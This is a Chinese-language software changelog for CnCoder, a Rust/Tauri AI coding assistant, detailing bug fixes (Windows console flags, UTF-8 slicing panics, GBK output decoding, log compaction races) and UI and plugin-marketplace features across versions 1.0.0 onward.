- **根因**：`execute_in_sandbox` 的 `#[cfg(target_os = "windows")]` 分支创建子进程时未设置 `CREATE_NO_WINDOW`，而同文件 `execute_directly` 已正确设置。
- **修复**：将 `Command::new(command).args(...).spawn()` 链改为先创建 `mut sandbox_cmd`，调用 `sandbox_cmd.creation_flags(0x08000000)` 再 spawn。
- **文件**：`crates/cncoder-sandbox/src/os_sandbox.rs`。

#### FIX-4.1: `compact_log` 写入器永久损坏 + 并发数据丢失 [High]
- **现象**：`session_log.rs` 的 `compact_log` 在 `std::fs::write` 或 `rename` 失败后，写入器永久留在 `None` 状态，后续所有 `append()` 调用返回 "日志写入器不可用"；多线程并发调用 `append()` 与 `compact_log()` 时，`replay()` 与 `take()` 之间的并发写入条目会被永久丢失。
- **根因**：
  1. `take()` 后若 `write`/`rename` 失败，函数直接返回 `Err`，写入器留在 `None`，未尝试恢复。
  2. `replay()` 在未持有写入器锁的情况下调用，并发 `append()` 的新条目不在 `entries` 中，文件被 rename 后丢失。
- **修复**：持有写入器锁贯穿整个 `compact_log` 过程（并发 `append()` 阻塞等待而非失败）；压缩前先 `flush` 落盘；无论 `write`+`rename` 是否成功都尝试重新打开文件恢复写入器；用 `and_then` 链式处理简化错误路径。
- **文件**：`crates/cncoder-core/src/session_log.rs`。

### 排查后确认非 bug（避免误改）

6 轮审查中以下候选项经反复验证确认为非 bug，未做修改：
- **UTF-8 字节切片**：`permission.rs`/`subagents.rs`/`skills.rs`/`hashline.rs`/`code_review.rs`/`render_core.rs`/`server/main.rs` 等 `&content[3..]`、`&header[7..]` 等切片均针对 ASCII 前缀且 `starts_with` 已保证长度。
- **前端 `JSON.parse`**：ChatPanel/Editor/usePlugins/Settings 全部有 try-catch 保护。
- **前端索引访问**：FileTree/GitPanel/ChatPanel/Editor/Layout/PluginManager/Dashboard 所有数组索引访问前均有 `length > 0` 守卫。
- **codegraph/session 存储**：session_store/session_store_sqlite/session_metrics/session_effort/conversation_export 均使用 `unwrap_or_else(into_inner)` 中毒恢复 + `checked_sub` 防纪元 panic + 原子写入。
- **server/并发竞态**：gateway/agent/agent_runtime/scheduler/edit_transaction/swarm/overnight/checkpoint/config_watcher/subagent/executor/batch/codegraph_tools/mcp 均无跨 await 持锁、无死锁、无未启用功能风险。
- **Tauri 命令服务端**：`lib.rs` 所有 `tokio::spawn`/`tokio::task::spawn` 均在 async tauri command 上下文中（与 `tauri::async_runtime::spawn` 行为等价），取消流程顺序正确，MCP 状态检查不持锁调用 `list_tools`。

### 测试
- `cargo check` 全工作区编译通过。
- `cargo test` 全部测试通过。
- 5 个 bug 修复均补充对应测试用例。

## [1.0.8] - 2026-08-03

### 修复与增强：文件树彩色图标 + 输出乱码 + 写文件闪窗

#### FEAT-001: 文件树图标按文件类型显示彩色图标
- **现象**：`FileTree.tsx` 的 `getFileIcon` 仅支持少数几种灰/单色图标（rs/ts/js/json/toml/yaml/md/txt），其余文件统一显示灰色默认图标，难以快速区分文件类型。
- **修复**：重写 `getFileIcon`，新增 20+ 种 react-icons/fi 图标（FiTerminal/FiDatabase/FiBox/FiLock/FiPackage/FiShield/FiImage/FiVideo/FiMusic/FiArchive/FiCpu/FiGitBranch 等），覆盖 60+ 扩展名与特殊文件名（Dockerfile/Makefile/LICENSE/README/package.json/Cargo.toml/.gitignore/.env 等），按语言/格式类别分配鲜明颜色（Rust 橙、TS 蓝、JS 黄、Python 绿、Go 青、Java 红、Vue 绿、Svelte 橙、SQL 粉、图片粉、视频紫、压缩包琥珀等），显著提升文件树可读性。
- **文件**：`gui/src/components/FileTree.tsx`。

#### FIX-002: 输出内容偶尔出现乱码（命令输出编码）
- **现象**：Agent 执行 `run_command`/`git_diff`/`git_log` 等工具，或 GUI Git 面板显示 git 输出时，中文内容偶现 `` 乱码，或长输出在某行后突然截断。
- **根因**：
  1. 中文 Windows 控制台默认代码页为 GBK（cp936），`git`/`cargo`/`python` 等命令的中文输出常以 GBK 编码；而代码统一用 `String::from_utf8_lossy` 解码，无效字节被替换为 U+FFFD（``）。
  2. 流式 `run_command` 使用 `tokio::BufReader::lines()`/`next_line()`，该方法假定 UTF-8；遇到 GBK 字节序列返回 `InvalidData` 错误，被当作"流结束"，导致后续输出全部丢失。
  3. `cncoder-tools`/`cncoder-core` 未引入 `encoding_rs`，无法做多编码回退。
- **修复**：
  1. 新增共享解码函数 `cncoder_tools::decode_output`：优先 UTF-8，失败则依次尝试 GBK/Shift_JIS/Big5，最终回退 `from_utf8_lossy`。
  2. `executor.rs` 所有命令输出（含自定义工具、`run_command` 非流式与流式、`git_diff`/`git_status`/`git_log`/`git_show`/`docker_run`/`search_content`/代码执行）改用 `decode_output`。
  3. 流式 `run_command` 改用 `read_until(b'\n')` 读取原始字节 + `decode_output` 解码，彻底修复 GBK 输出截断问题。
  4. `post_edit.rs`（lint/test/format 输出）改用 `decode_output`。
  5. GUI `lib.rs` 全部 git/linter/formatter 命令输出改用既有的 `decode_terminal_output`（同样的多编码回退逻辑）。
  6. 为 `cncoder-tools` 添加 `encoding_rs = "0.8"` 依赖。
- **文件**：`crates/cncoder-tools/src/lib.rs`、`crates/cncoder-tools/src/executor.rs`、`crates/cncoder-core/src/post_edit.rs`、`crates/cncoder-tools/Cargo.toml`、`gui/src-tauri/src/lib.rs`。

#### FIX-003: 写文件时闪现控制台窗口（Windows CREATE_NO_WINDOW）
- **现象**：Windows 上写文件/操作文件时偶尔闪现黑色控制台窗口后消失。
- **根因**：部分 `std::process::Command::new` 调用未设置 `CREATE_NO_WINDOW` (0x08000000) 标志，Windows 默认会为子进程创建控制台窗口。
- **修复**：
  1. `open_in_explorer`（GUI 右键"在资源管理器中打开"）的 `explorer` 调用补齐 `creation_flags(CREATE_NO_WINDOW)`。
  2. `code_validation.rs` 中 14 处子进程调用（cargo/python/npx/node/go/javac/npm/mvn/ruff 的编译/测试/lint 检查）统一通过新增的 `command_no_window` 辅助函数附加 `CREATE_NO_WINDOW`，避免任何校验路径闪窗。
- **文件**：`gui/src-tauri/src/lib.rs`、`crates/cncoder-core/src/code_validation.rs`。

## [1.0.7] - 2026-08-03

### 修复与增强：取消推理bug + 连接状态同步 + 内容折叠 + 推理深度设置

#### FIX-001: 取消推理后无法再次推理（Critical）
- **现象**：用户点"取消推理"后，再次输入内容总是提示"推理已被用户取消"，点重试也无效。
- **根因**：`CancellationToken` 一旦 cancel 无法恢复。`AgentLoop::new` 从共享的 `ToolExecutor` context 克隆 token，而 `state.executor`（`Arc<ToolExecutor>`）跨推理复用。取消后 token 永久 cancelled，后续每次推理都克隆到已取消的 token，导致推理循环立即退出且所有工具调用返回"被取消"。
- **修复**：新增 `ToolExecutor::clone_shared_with_fresh_token` 方法，每次推理创建共享所有 Arc 状态（undo_stack、permission_rules 等）但含全新 cancellation_token 的执行器。原 `state.executor` 的 token 从不被取消。
- **文件**：`crates/cncoder-tools/src/executor.rs`、`gui/src-tauri/src/lib.rs`。

#### FIX-002: 切换模型后右下角状态总显示"未连接"（P1）
- **现象**：切换模型后不管模型是否可用，状态栏总显示"未连接"。
- **根因**：`handleModelChange` 只更新 `currentModel` 状态，不触发健康检查。`health_check` 命令也不支持检查指定模型。
- **修复**：`health_check` 新增可选 `model` 参数；`handleModelChange` 切换模型后立即调用 `health_check` 检查该模型可用性并同步连接状态；监听 Settings 保存后的 `config-changed` 事件刷新连接状态。
- **文件**：`gui/src-tauri/src/lib.rs`、`gui/src/components/Layout.tsx`。

#### FEAT-003: 空响应/守门提示折叠显示（P2）
- **背景**：空响应警告（"⚠️ 模型返回了空响应"）包含多行详情，占用过多聊天空间。
- **修复**：warning 类型消息默认只显示首行摘要，详情通过"详情/收起"按钮展开/折叠。
- **文件**：`gui/src/components/ChatPanel.tsx`。

#### FEAT-004: 长助手消息折叠显示（P2）
- **背景**：推理内容输出过长时，聊天面板被大量文本占满。
- **修复**：超过 30 行的助手消息默认折叠，显示前 10 行 + "已折叠 N 行" + 后 5 行，提供"展开全部/收起"按钮。
- **文件**：`gui/src/components/ChatPanel.tsx`。

#### FEAT-005: 任务树自动刷新（P2）
- **背景**：Agent 完成任务后任务树状态不会实时更新。
- **修复**：TaskTreeView 监听 `agent-event` 事件，在工具调用完成/推理完成时自动刷新任务树（500ms 防抖）。
- **文件**：`gui/src/components/TaskTreeView.tsx`。

#### FEAT-006: 推理深度设置（P1）
- **背景**：用户需要在设置中调整推理深度。
- **修复**：`EffortLevel` 枚举新增 `None` 变体（不推理，禁用扩展思考）。状态栏推理深度选项改为：不推理/浅推理/中等推理/深度推理（默认中等）。`set_effort_level` 命令和配置解析均支持 "none"。
- **文件**：`crates/cncoder-models/src/types.rs`、`crates/cncoder-core/src/agent.rs`、`gui/src-tauri/src/lib.rs`、`gui/src/components/StatusBar.tsx`。

#### 测试
- TypeScript 编译通过（`tsc --noEmit`）。
- Rust 编译通过（`cargo check --bin cncoder-gui`）。
- cncoder-models 全部 205 个单元测试通过。

## [1.0.6] - 2026-08-03

### 新功能：资源管理器右键菜单增强 + 多级目录展开修复

#### FIX-001: 二级及更深目录无法展开（Critical）
- **现象**：点击一级目录可以展开二级目录，但点击二级目录无法展开三级及更深目录。
- **根因**：`FileTreeNode` 的 memo 比较函数只检查当前节点的展开状态（`expandedDirs.has(entry.path)`），不检查 `expandedDirs`/`dirChildren` 引用变化。当二级目录展开时，一级目录的展开状态和子目录列表未变，一级节点不重渲染，导致二级节点接收不到新的 `expandedDirs` prop，无法展开。
- **修复**：修改 memo 比较函数，当 `expandedDirs` 或 `dirChildren` 引用变化时所有节点重渲染。对中等规模文件树性能开销可接受。
- **文件**：`gui/src/components/FileTree.tsx`。

#### FEAT-002: 右键菜单功能增强（P1）
- **背景**：原右键菜单仅有"删除"（文件）或"新建文件/新建文件夹/刷新/删除"（目录），功能过于简陋。
- **新增菜单项**：
  - **重命名**：弹出对话框输入新名称，调用后端 `rename_file` 命令（文件和目录都支持）。
  - **复制**：将文件/目录路径存入剪贴板状态，操作类型为 copy。
  - **剪切**：将文件/目录路径存入剪贴板状态，操作类型为 cut。
  - **粘贴**：在目录中粘贴剪贴板内容（复制调用 `copy_entry`，剪切调用 `rename_file` 移动）。剪贴板为空时禁用。
  - **复制路径**：使用 `navigator.clipboard.writeText` 复制完整路径到系统剪贴板。
  - **在资源管理器中打开**：调用后端 `open_in_explorer` 命令，在 Windows 资源管理器/Finder/xdg-open 中打开（仅目录）。
- **菜单结构**：使用分隔符分组（新建/粘贴 → 重命名/复制/剪切/复制路径 → 资源管理器/刷新 → 删除），符合主流编码工具习惯。
- **UI 改进**：菜单最小宽度 180px，禁用项半透明+不可点击，分隔符 1px 灰线。
- **文件**：`gui/src/components/FileTree.tsx`。

#### FEAT-003: 新增后端文件操作命令（P1）
- `rename_file`：重命名/移动文件或目录（使用 `tokio::fs::rename`），带路径验证。
- `copy_entry`：复制文件或目录（文件用 `tokio::fs::copy`，目录用递归复制 `copy_dir_recursive`），带路径验证。
- `open_in_explorer`：在系统文件资源管理器中打开（Windows: explorer，macOS: open，Linux: xdg-open），带路径验证。
- `copy_dir_recursive`：递归复制目录的辅助函数。
- 所有命令均使用 `validate_path_within_root` 确保路径在项目根目录内，防止越权访问。
- **文件**：`gui/src-tauri/src/lib.rs`。

#### 测试
- TypeScript 编译通过（`tsc --noEmit`）。
- Rust 编译通过（`cargo check --bin cncoder-gui`）。

## [1.0.5] - 2026-08-03

### 修复：闪退问题修复 + 调试日志增强

#### FIX-001: Agent 字符串字节边界 panic（Critical）
- **现象**：用户发送包含中文的消息时，应用闪退。日志记录 `PANIC at agent.rs:5507: end byte index 80 is not a char boundary; it is inside '、'`。
- **根因**：`format!("CnCoder 自主任务: {}", &user_message[..user_message.len().min(80)])` 使用字节切片截断用户消息，80 字节落在中文字符（3 字节 UTF-8）中间导致 panic。出现 2 次。
- **修复**：用 `user_message.chars().take(80).collect::<String>()` 代替字节切片，按字符安全截断。
- **文件**：`crates/cncoder-core/src/agent.rs`。

#### FIX-002: 窗口关闭时 tokio::spawn 无 runtime 上下文 panic（Critical）
- **现象**：关闭窗口时应用闪退。日志记录 `PANIC at lib.rs:7708: there is no reactor running, must be called from the context of a Tokio 1.x runtime`。
- **根因**：窗口关闭回调（`on_window_event` 的 `CloseRequested`）不在 Tokio runtime guard 上下文中，直接调用 `tokio::spawn` 会 panic。违反 project memory 硬约束"Tauri async tasks must use tauri::async_runtime::spawn"。
- **修复**：将 `tokio::spawn` 改为 `tauri::async_runtime::spawn`。同时将配置热重载任务（lib.rs:740）的 `tokio::spawn` 也统一改为 `tauri::async_runtime::spawn`。
- **文件**：`gui/src-tauri/src/lib.rs`。

#### FIX-003: render_core 字符串字节边界 panic 修复（P1）
- **现象**：工具输出包含中文且超过截断长度时可能 panic。
- **根因**：`&output[..max_len]` 使用字节切片，`max_len = term_width * 10` 可能不在字符边界上。
- **修复**：用 `output.chars().take(max_len).collect::<String>()` 代替字节切片。
- **文件**：`crates/cncoder-core/src/render_core.rs`。

#### FEAT-004: 调试日志增强（P2）
- **背景**：项目仍需调试打磨，需要在关键路径添加日志方便排查问题。
- **新增日志点**：
  - `agent.rs`：Agent 主循环每次迭代开始（`Agent 迭代 #N 开始，状态: X`）、工具执行前后（`开始执行工具: X` / `工具 X 执行完成`）、Agent Loop 正常结束（`Agent Loop 正常结束，共迭代 N 次`）。
  - `lib.rs`：`stop_inference`、`delete_session`、`new_session`、`branch_session` 命令入口日志；窗口焦点变化日志（`窗口焦点变化: focused=X`）。
  - `session_store.rs`：会话保存/加载入口日志（`保存会话: X` / `加载会话: X`）。
- **文件**：`crates/cncoder-core/src/agent.rs`、`gui/src-tauri/src/lib.rs`、`crates/cncoder-core/src/session_store.rs`。

## [1.0.4] - 2026-08-03

### 新功能：对话输入持久化 + 历史输入 + 消息格式化美化

#### FEAT-001: 输入草稿持久化（Critical）
- **背景**：Layout 使用 `switch` 条件渲染右侧面板，切换到仪表盘/插件管理/Git 等面板时 ChatPanel 被卸载，所有 `useState` 和 `useRef` 丢失，导致用户已输入的未发送内容消失。
- **改造**：
  - 新增 localStorage 持久化层：组件挂载时从 `cncoder:input-drafts` 恢复草稿 Map，组件卸载时序列化保存。
  - `input` 变化时实时保存到 `inputDraftsRef`（不再等会话切换才保存），确保任何时刻卸载都能恢复。
  - 保留会话切换草稿恢复逻辑，与持久化层协同工作。
- **文件**：`gui/src/components/ChatPanel.tsx`。

#### FEAT-002: 上下箭头历史输入浏览（P1）
- **背景**：用户希望输入框为空时按上/下箭头能快速浏览之前发送过的消息，类似终端的历史命令功能。
- **改造**：
  - 新增 `inputHistory` state，从 `cncoder:input-history` 初始化，最多保存 50 条。
  - `handleSend` 中将发送的消息添加到历史（去重最新一条），同步持久化到 localStorage。
  - `handleKeyDown` 中：当输入框为空且无斜杠/引用补全弹窗时，ArrowUp 浏览上一条历史，ArrowDown 浏览下一条历史。首次按上箭头跳到最新一条，到达最新后按 Down 清空输入框退出浏览模式。
  - `handleInputChange` 中用户手动编辑时自动退出历史浏览模式（重置 `historyNavIndexRef`）。
  - 浏览历史时光标自动移到末尾。
- **文件**：`gui/src/components/ChatPanel.tsx`。

#### FEAT-003: LLM 输出消息格式化美化（P1）
- **背景**：原 `MarkdownContent` 仅使用 `prose prose-invert prose-sm max-w-none`，行距偏窄、段落间距小、字体偏粗，大段文字看起来"一大团"。
- **改造**：
  - 行距加大：`leading-[1.7]`（约从默认 1.5 提升到 1.7，提升幅度约 10%）。
  - 段落间距加大到 0.5 行：`[&_p]:my-2.5`（10px，约 0.5 行）。
  - 字体粗细变细：`font-light`（300，比默认 400 更细），标题保持 `font-normal`（400）以保持层次。
  - 列表间距优化：`[&_ul]:my-2.5`、`[&_ol]:my-2.5`、`[&_li]:my-1`。
  - 代码块/引用/分隔线间距优化：`[&_pre]:my-3`、`[&_blockquote]:my-3`、`[&_hr]:my-4`。
- **文件**：`gui/src/components/ChatPanel.tsx`。

#### 测试
- TypeScript 编译通过（`tsc --noEmit`）。

## [1.0.3] - 2026-08-03

### 新功能：Toast 系统统一化 + 插件市场国内可用性改造

#### FEAT-001: Toast 提示系统统一化（P1）
- **背景**：原 Toast 系统仅 4 种基础类型（success/error/info/warning），使用字符图标（✓/✕/ℹ/⚠），不区分错误性质。DiffViewer 中"加载检查点失败: 检查点管理器未初始化"和 GitPanel 中"当前项目目录不是 Git 仓库，请先在设置中配置项目根目录或执行 git init"等提示不友好，将后端错误直接抛给用户。
- **改造**：
  - `Toast.tsx` 重构：使用 `react-icons/fi` SVG 图标替代字符图标，新增 5 种语义分类（network/config/git/checkpoint/default），每种分类对应专属图标（FiWifiOff/FiSettings/FiGitBranch/FiRefreshCw）。
  - 新增 `toastApi` 便捷 API：`toastApi.network()`、`toastApi.config()`、`toastApi.git()`、`toastApi.checkpoint()` 等，自动归类语义并设置合理时长。
  - 新增 `toastWithAction()` 函数：支持带操作按钮的 toast，用于引导用户前往某处修复问题。
  - 视觉增强：添加左侧 4px 彩色边框，区分错误性质；文字支持自动换行；操作按钮使用半透明背景。
- **文件**：`gui/src/components/Toast.tsx`。

#### FEAT-002: 不友好提示替换（P1）
- **DiffViewer.tsx**：`toast('error', '加载检查点失败: ${e}')` 替换为语义化提示。检测"未初始化"错误时提示"检查点系统尚未就绪，请先在聊天中发送一条消息以创建会话"；检测网络错误时使用 `toastApi.network()`；其他错误使用 `toastApi.checkpoint()`。
- **GitPanel.tsx**：`toast("warning", "当前项目目录不是 Git 仓库，请先在设置中配置项目根目录或执行 git init")` 替换为简短提示"当前目录不是 Git 仓库，无法显示 Git 状态"，并带"打开设置"操作按钮。点击按钮通过全局事件 `cncoder:open-settings` 触发 Layout 打开设置面板。同时优化 Git 未安装、超时等其他错误的提示文案。
- **Layout.tsx**：新增 `cncoder:open-settings` 全局事件监听器，让任意组件都能通过 `window.dispatchEvent(new CustomEvent("cncoder:open-settings"))` 打开设置。
- **文件**：`gui/src/components/DiffViewer.tsx`、`gui/src/components/GitPanel.tsx`、`gui/src/components/Layout.tsx`。

#### FEAT-003: 插件市场默认源改造（Critical）
- **背景**：原默认市场源 `claude-official` 指向 `anthropics/claude-plugins-official`（仓库存在但命名误导），`cncoder-official` 指向 `cncoder-community/cncoder-skills-official`（仓库不存在）。国内用户访问 `raw.githubusercontent.com` 经常超时，导致市场一直处于"正在加载中"状态，无法浏览安装插件。
- **调研**：实际访问验证了 5 个国内 AI 编程助手（Trae/CodeBuddy/通义灵码/文心快码/Cursor）和 7 个候选 GitHub 仓库，确认 4 个真实存在且活跃维护的市场源。
- **改造**：
  - `marketplace.rs` 默认市场源从 2 个（含 1 个虚假）替换为 4 个经实际访问验证真实存在的源：
    1. `anthropic-official`（`anthropics/claude-plugins-official`，200+ 大厂插件）
    2. `anthropic-skills`（`anthropics/skills`，官方 Skills 标准实现）
    3. `anthropic-claude-code`（`anthropics/claude-code`，13 个官方插件）
    4. `wshobson-agents`（`wshobson/agents`，94 个社区插件）
  - 新增 `migrate_legacy()` 方法：自动迁移旧版配置——清理不存在的 `cncoder-official` 源、将旧 `claude-official` 重命名为 `anthropic-official`、补充缺失的默认源、保留用户自定义源。`MarketplaceConfig::load()` 加载时自动调用。
  - CLI `parse_market_ref` 默认市场名从 `cncoder-official` 改为 `anthropic-official`（GUI 和 CLI 同步）。
- **文件**：`crates/cncoder-plugins/src/marketplace.rs`、`crates/cncoder-cli/src/main.rs`、`gui/src-tauri/src/lib.rs`。

#### FEAT-004: Gitee 源类型支持（P1）
- **背景**：国内用户访问 GitHub 不稳定，需要支持 gitee.com 作为镜像源。
- **改造**：
  - `parse_source()` 新增 `https://gitee.com/owner/repo` URL 识别，标记为 `gitee` 源类型，默认分支 `master`（gitee 默认分支多为 master）。
  - 新增 `fetch_manifest_gitee()` 方法：使用 gitee raw 文件 URL（`https://gitee.com/{owner}/{repo}/raw/{branch}/{path}`）拉取清单。
  - `fetch_manifest()` 新增 `gitee` 分支处理。
- **文件**：`crates/cncoder-plugins/src/marketplace.rs`。

#### FEAT-005: GitHub CDN Fallback 机制（Critical）
- **背景**：国内访问 `raw.githubusercontent.com` 经常超时或被屏蔽，导致市场清单拉取失败。
- **改造**：
  - 重写 `fetch_manifest_github()`：按以下顺序尝试 6 个候选 URL：
    1. `raw.githubusercontent.com` 直连（主路径 `.claude-plugin/marketplace.json`）
    2. `cdn.jsdelivr.net` jsdelivr CDN（国内有节点）
    3. `gh-proxy.com` GitHub 代理
    4-6. 同上三个镜像的备用路径（根目录 `marketplace.json`）
  - 新增 `fetch_manifest_from_urls()` 辅助方法：按顺序尝试 URL 列表，第一个成功返回的响应用作解析，所有 URL 失败时返回包含所有尝试详情的友好错误。
  - 错误信息包含：市场名、尝试的 URL 数量、最后一个错误、首个尝试地址、修复建议（检查网络/改用 Gitee 镜像/配置代理）。
- **文件**：`crates/cncoder-plugins/src/marketplace.rs`。

#### FEAT-006: 市场加载失败提示优化（P1）
- **背景**：原 `PluginManager.tsx` 中市场加载状态提示不区分"加载中"、"无市场源"、"无结果"三种状态，且 `searchMarketplace` hook 吞掉错误返回空数组，前端无法区分"无结果"和"加载失败"。
- **改造**：
  - `usePlugins.ts` 的 `searchMarketplace` 不再 catch 错误，让调用方能区分"无结果"和"加载失败"。
  - `marketplace_search` Tauri 命令：当所有市场源都拉取失败时返回 `Err`（包含每个市场的错误详情），而非静默返回空数组。
  - `PluginManager.tsx` `handleMarketSearch`：catch 分支根据错误内容使用 `toastApi.network()` 给出友好提示——超时提示"国内访问 GitHub 可能不稳定，建议添加 Gitee 镜像源"，404 提示"市场清单文件不存在"，其他错误显示详情。
  - 搜索结果区域：区分"加载中"（旋转图标 + "正在从市场源拉取技能清单…"）、"无市场源"（提示添加市场源 + 推荐源列表）、"无结果"（提示更换关键词 + 网络问题排查）三种状态。
- **文件**：`gui/src/hooks/usePlugins.ts`、`gui/src-tauri/src/lib.rs`、`gui/src/components/PluginManager.tsx`。

#### 测试
- 新增 6 个单元测试覆盖 gitee URL 解析、新默认市场源、迁移逻辑（清理虚假源、重命名旧源、保留用户自定义源）。
- `cncoder-plugins` 全部 35 个 marketplace 测试通过。
- Rust 编译通过（`cargo check`），TypeScript 编译通过（`tsc --noEmit`）。

## [1.0.2] - 2026-08-03

### Bug 修复：状态栏连接状态 + CodeGraph 索引栈溢出闪退 + panic 日志

#### BUG-001: 已验证模型在状态栏显示"未连接"（P1）
- **根因**：用户在模型配置中验证 deepseek/ECLOUD 自定义模型后，后端 ConfigWatcher 热重载配置并 emit `config-reloaded` 事件，但前端未监听该事件，导致状态栏的健康检查状态未更新，持续显示"未连接"。
- **修复**：`Layout.tsx` 新增 `config-reloaded` 事件监听器，收到事件后重新调用 `get_config` 加载配置，触发依赖 `config?.default_provider` 的健康检查 `useEffect` 重新执行。
- **文件**：`gui/src/components/Layout.tsx`。

#### BUG-002: 执行任务时创建 .codegraph 后闪退（Critical）
- **根因**：`send_message` 中 CodeGraph 自动索引使用 `tokio::task::spawn_blocking`（默认 2MB 栈），tree-sitter 解析深度嵌套代码时递归过深导致 native 栈溢出（segfault）。`catch_unwind` 无法捕获 native 崩溃，整个进程被操作系统直接杀死，无任何日志记录。
- **修复**：改用 `std::thread::Builder::spawn` 创建独立线程并设置 8MB 栈大小（`stack_size(8 * 1024 * 1024)`），外层包装 `tokio::task::spawn` 保持 async 接口。8MB 栈可显著降低 tree-sitter 递归解析的栈溢出风险。
- **文件**：`gui/src-tauri/src/lib.rs` send_message 函数。

#### BUG-003: Release 模式闪退无日志记录（P1）
- **根因**：`windows_subsystem = "windows"` 模式下无控制台窗口，panic 信息仅输出到 stderr 而丢失，导致闪退后无法排查。
- **修复**：在 `run()` 函数中日志系统初始化后安装全局 panic hook，捕获 panic 的位置、payload 和 backtrace，通过 `tracing::error!` 写入日志文件，同时保留默认 hook 行为。
- **文件**：`gui/src-tauri/src/lib.rs` run 函数。

#### 验证
- Release exe 启动后持续运行无崩溃，日志无 PANIC 记录。
- 状态栏配置变更后正确更新连接状态。

## [1.0.1] - 2026-08-02

### Bug 修复：GUI 启动崩溃 + 测试修复

#### BUG-001: GUI 启动后约 6 秒崩溃（Critical）
- **根因**：Tauri setup 钩子是同步闭包，不在 Tokio runtime guard 上下文中。`spawn_session_backup_pruning_task` 内部调用 `tokio::spawn` 触发 panic（"there is no reactor running, must be called from the context of a Tokio 1.x runtime"），退出码 0xC0000409（STATUS_STACK_BUFFER_OVERRUN）。
- **修复**：将 setup 钩子中的 `spawn_session_backup_pruning_task` 调用替换为 `tauri::async_runtime::spawn`，通过全局 runtime handle 在任意上下文中派发任务到 Tauri 内部的 Tokio runtime。
- **验证**：Release exe 运行 30+ 秒持续存活，stderr 显示后台清理任务正常启动（"启动后台清理过期 .bak 备份"）。
- **文件**：`gui/src-tauri/src/lib.rs` setup 钩子。

#### BUG-002: boundary_write_file_huge_content 测试断言修复
- **根因**：`cap_tool_output` 将工具输出截断到 512KB（MAX_TOOL_OUTPUT_CHARS），5MB 文件读取后输出被截断，原断言 `read_content.len() > content.len()` 不成立。
- **修复**：将断言改为验证截断提示存在（`read_content.contains("工具输出已被截断")`），正确反映大输出的预期行为。
- **文件**：`crates/cncoder-tools/tests/boundary_resource_fault.rs`。

#### 集成测试验证
- Rust 单元测试：`cargo test --workspace` 全部通过（models 205/205, plugins 149/149, tools 725/725, sandbox 79/79 等）。
- Release exe 启动测试：进程 30+ 秒持续存活，无崩溃，后台清理任务正常运行。
- 边界测试：10/10 全部通过。

## [1.0.0] - 2026-08-02

### 正式发布：UX 精致化 + Inline 补全优化 + Diff 预览完善 + 安全加固

从 Alpha 阶段升级到正式发布版本。本轮完成 UX 精致度提升、Inline 补全优化、Diff 预览全面覆盖、多文件批量 diff 面板、CodeGraph 上下文集成，以及 3 项安全/健壮性修复。

#### UX 精致化提升

##### UX-001: Diff 视觉精致度 — inline/split 切换 + 统计摘要 + 工具栏精致化
- **Editor.tsx**：新增 `diffViewMode` 状态（"split" | "inline"），支持分屏/内联 diff 视图一键切换。
- **Editor.tsx**：新增 `computeDiffStats` 函数，基于行级集合差集计算 +X/-Y 变更统计，O(n+m) 复杂度。
- **Editor.tsx**：重新设计 Diff 工具栏：图标化布局 + 绿色加号/红色减号统计 + 分屏/内联切换按钮 + 分隔线 + 精致化 Accept/Reject/Close 按钮。
- **DiffEditor**：`renderSideBySide` 从硬编码 `true` 改为 `diffViewMode === "split"` 动态切换。

##### UX-002: 流式输出光标动画
- **index.css**：新增 `@keyframes cursor-blink` 动画 + `.streaming-cursor` 类（2px 宽度、accent 色、1s 闪烁）。
- **ChatPanel.tsx**：流式输出（isStreaming）文本末尾添加 `<span className="streaming-cursor" />`，实现打字机光标效果。

##### UX-003: 工具调用卡片视觉层级
- **ChatPanel.tsx**：工具卡片添加 `fade-in` 入场动画。
- **ChatPanel.tsx**：卡片边框按状态着色（error=红色边框、file editing=accent 边框、default=标准边框）。
- **ChatPanel.tsx**：工具图标按状态着色（error=红、success=绿、running=黄）。
- **ChatPanel.tsx**：运行状态从 `animate-pulse` 改为 `subtle-pulse`（更柔和的 1.5s 脉冲）。
- **ChatPanel.tsx**：Diff 预览指示器使用 accent 色 + 10px 字号，更精致。

##### UX-004: 全局过渡动画 + 滚动条美化
- **index.css**：新增 `fade-in`（0.2s 淡入+上移）、`slide-down`（0.25s 展开）、`subtle-pulse`（1.5s 脉冲）动画。
- **index.css**：新增 `.diff-stat-add` / `.diff-stat-del` 样式类。
- **index.css**：WebKit 滚动条美化（8px 宽、圆角、半透明、hover 加深）。

#### Inline 补全优化

##### INLINE-001: LRU 缓存
- **useInlineCompletion.ts**：新增 djb2 哈希函数 + LRU 缓存（60s TTL、50 条上限、按时间戳淘汰）。
- 缓存命中时跳过 `invoke("inline_completion")` 网络请求，直接返回缓存结果。

##### INLINE-002: 快速模型自动选择
- **lib.rs `inline_completion`**：优先使用快速模型（Groq > DeepSeek > Ollama），降低补全延迟。
- 遍历已配置提供商，按优先级匹配 `ProviderType`，使用提供商首个模型调用 `provider.chat()`。
- 全部快速模型失败时回退到 `router.route_and_chat()` 默认路由。
- 提取 `clean_completion` 辅助函数消除重复代码。

##### INLINE-003: CodeGraph 符号上下文集成
- **lib.rs `inline_completion`**：从 CodeGraph 数据库查询当前文件的已定义符号（函数/类/方法签名）。
- 将符号签名注入补全 prompt（"当前文件已定义的符号（供参考，不要重复定义）"），提升补全质量。
- 通过 `state.project_root` 定位 `.codegraph/codegraph.db`，`CodeGraph::init_or_open` 打开数据库，`get_nodes_by_file` 查询符号。

#### Diff 预览完善

##### DIFF-001: 扩展 diff 工具覆盖（2 → 8 种）
- **Editor.tsx**：`EDIT_TOOLS` 集合从 `write_file`/`edit_file` 扩展到 8 种编辑工具（含 `multi_edit`/`multi_file_edit`/`hash_edit`/`syntax_aware_edit`/`insert_at_line`/`replace_lines`）。
- **Editor.tsx**：`FILE_OP_TOOLS` 集合（`delete_file`/`move_file`/`copy_file`/`create_directory`）显示操作摘要 toast 通知。

##### DIFF-002: 未打开文件自动读取 + 新标签创建
- **Editor.tsx**：`tool_call_started` 时若文件未在编辑器中打开，主动 `invoke("read_file")` 读取内容作为 diff 基线。
- **Editor.tsx**：`tool_call_finished` 时为未打开的文件创建新标签页并直接进入 diff 模式。

##### DIFF-003: 竞态条件修复
- **Editor.tsx**：`tool_call_started` 改为两遍策略——先同步收集已打开标签条目并立即 `pendingDiffs.set()`，再异步读取未打开文件追加。避免 `tool_call_finished` 在 `await read_file` 完成前触发导致 diff 丢失。

##### DIFF-004: 多文件批量 diff 面板
- **Editor.tsx**：导出 `extractFilePaths` 函数，支持 3 种参数格式（`file_path`/`path`、`edits[]` 数组、`source`/`destination`）。
